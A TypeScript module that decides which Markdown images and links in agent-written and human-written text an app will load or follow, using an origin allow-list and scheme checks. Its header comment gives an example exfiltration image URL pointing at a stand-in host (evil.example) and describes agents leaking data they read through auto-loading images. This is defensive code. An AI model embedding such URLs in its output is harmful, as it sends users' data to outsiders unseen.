import { defaultUrlTransform } from "react-markdown";

/*
 * What Markdown from agents and people may make the browser fetch on its own. Text an agent
 * writes can carry an image whose URL holds data it read (`![](https://evil.example/?d=…)`), and
 * an image loads with no click. So images load only from places that are ours: this app's
 * origin, the storage service, and `data:` and `blob:` images. Anything else becomes a link the
 * person can choose to open, showing where it goes.
 */

export interface ImagePolicy {
  /** Origins images may load from, such as the app's and the storage service's. */
  origins: readonly string[];
}

export type ImageDecision =
  | { load: true; src: string }
  | { load: false; href: string | null; host: string | null };

const DATA_IMAGE = /^data:image\/(?:png|gif|jpe?g|webp|avif|bmp|x-icon);/i;

function originOf(url: string): string | null {
  try {
    return new URL(url).origin;
  } catch {
    return null;
  }
}

/** The origins of these URLs, skipping any that don't parse. */
export function imageOrigins(urls: ReadonlyArray<string | null | undefined>): string[] {
  const origins = new Set<string>();
  for (const url of urls) {
    const origin = url ? originOf(url) : null;
    if (origin && origin !== "null") origins.add(origin);
  }
  return [...origins];
}

/**
 * Whether an image may load. `base` resolves relative URLs (the app's own address), which then
 * count as same-origin.
 */
export function decideImage(src: string | null | undefined, policy: ImagePolicy, base: string): ImageDecision {
  const raw = (src ?? "").trim();
  if (!raw) return { load: false, href: null, host: null };
  if (DATA_IMAGE.test(raw) || raw.toLowerCase().startsWith("blob:")) return { load: true, src: raw };
  let url: URL;
  try {
    url = new URL(raw, base);
  } catch {
    return { load: false, href: null, host: null };
  }
  if (url.protocol !== "https:" && url.protocol !== "http:") return { load: false, href: null, host: null };
  if (policy.origins.includes(url.origin)) return { load: true, src: url.href };
  return { load: false, href: url.href, host: url.host };
}

/**
 * Where a link in a run's summary may lead (features/runs/summary-text.tsx), or null when it may
 * lead nowhere and stays words:
 * - `app`: a page of this app, at its origin (an item's `url` the MCP tools gave the agent), or a
 *   path under `/w/`. It opens here, with the router.
 * - `path`: a workspace path (`/Marketing/Launch plan.md`). It opens as that file or folder when
 *   the tree has it.
 * - `external`: an https page elsewhere. It opens in a new tab, with no opener and no referrer.
 * Plain http elsewhere, other schemes (`javascript:`, `mailto:`, `data:`), relative addresses and
 * paths with `.` or `..` lead nowhere.
 */
export type LinkTarget = { kind: "app"; path: string } | { kind: "path"; path: string } | { kind: "external"; href: string };

export function linkTarget(href: string | null | undefined, origin: string): LinkTarget | null {
  const raw = (href ?? "").trim();
  // eslint-disable-next-line no-control-regex -- control characters never belong in an address
  if (!raw || /[\u0000-\u001f\u007f]/.test(raw)) return null;
  if (raw.startsWith("/") && !raw.startsWith("//") && !raw.startsWith("/\\")) {
    if (/^\/w(?:[/?#]|$)/.test(raw)) return { kind: "app", path: raw };
    const path = decodedPath(raw.replace(/[?#].*$/, "")).replace(/\/+$/, "");
    const segments = path.split("/").slice(1);
    return segments.length && segments.every((segment) => segment && segment !== "." && segment !== "..") ? { kind: "path", path } : null;
  }
  let url: URL;
  try {
    url = new URL(raw);
  } catch {
    // A relative address ("notes.md") isn't a place anyone can follow from a summary.
    return null;
  }
  if ((url.protocol === "https:" || url.protocol === "http:") && url.origin === origin) {
    return { kind: "app", path: `${url.pathname}${url.search}${url.hash}` };
  }
  return url.protocol === "https:" ? { kind: "external", href: url.href } : null;
}

function decodedPath(path: string): string {
  try {
    return decodeURIComponent(path);
  } catch {
    return path;
  }
}

/**
 * react-markdown's URL check, widened only for image sources it would otherwise drop (`data:`
 * images and `blob:`), which `decideImage` then judges. Links keep the default: http(s), mail and
 * relative URLs; `javascript:` and the like are removed.
 */
export function markdownUrlTransform(url: string, key: string): string {
  if (key === "src" && (DATA_IMAGE.test(url) || url.toLowerCase().startsWith("blob:"))) return url;
  return defaultUrlTransform(url);
}
